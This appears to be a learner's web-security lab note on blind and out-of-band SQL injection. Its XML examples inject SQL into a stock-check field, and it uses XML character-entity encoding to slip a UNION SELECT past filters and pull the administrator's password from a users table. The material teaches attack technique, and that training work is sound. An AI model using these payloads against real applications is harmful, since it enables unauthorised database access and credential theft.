## Lab 16: SQL injection using out-of-band (OAST)
Exploiting blind `SQL` injection using out-of-band `OAST` techniques 
Consists of executing an `SQL` query that triggers a `DNS` lookup to an external controled `DNS` server the attacker is able to check.

Depending on `SQL` langauge `DB` server, syntax changes.
Out-of-band `OAST` techniques are a powerful way to detect and exploit blind `SQL` injection, due to the high chance of success and the ability to directly exfiltrate data within the out-of-band channel. For this reason, `OAST` techniques are often preferable even in situations where other techniques for blind exploitation do work.

### SQL injection in different contexts.
Some websites take input in `JSON` or `XML` format and use this to query the database.
Example:
```xml
<stockCheck>
    <productId>123</productId>
    <storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId>
</stockCheck>
```
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>2</productId>
    <storeId>2 &#x53;ELECT password FROM users WHERE username='administrator'</storeId>
</stockCheck>
```
Example of successful attack using payload obfuscation:

```xml
<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>2</productId><storeId>2 &#x55;&#x4E;&#x49;&#x4F;&#x4E;&#x20;&#x53;&#x45;&#x4C;&#x45;&#x43;&#x54;&#x20;&#x70;&#x61;&#x73;&#x73;&#x77;&#x6F;&#x72;&#x64;&#x20;&#x46;&#x52;&#x4F;&#x4D;&#x20;&#x75;&#x73;&#x65;&#x72;&#x73;&#x20;&#x57;&#x48;&#x45;&#x52;&#x45;&#x20;&#x75;&#x73;&#x65;&#x72;&#x6E;&#x61;&#x6D;&#x65;&#x3D;&#x27;&#x61;&#x64;&#x6D;&#x69;&#x6E;&#x69;&#x73;&#x74;&#x72;&#x61;&#x74;&#x6F;&#x72;&#x27;
</storeId></stockCheck>
```
Where the following query is `XML` encoded:
```sql
UNION SELECT password FROM users WHERE username='administrator'
```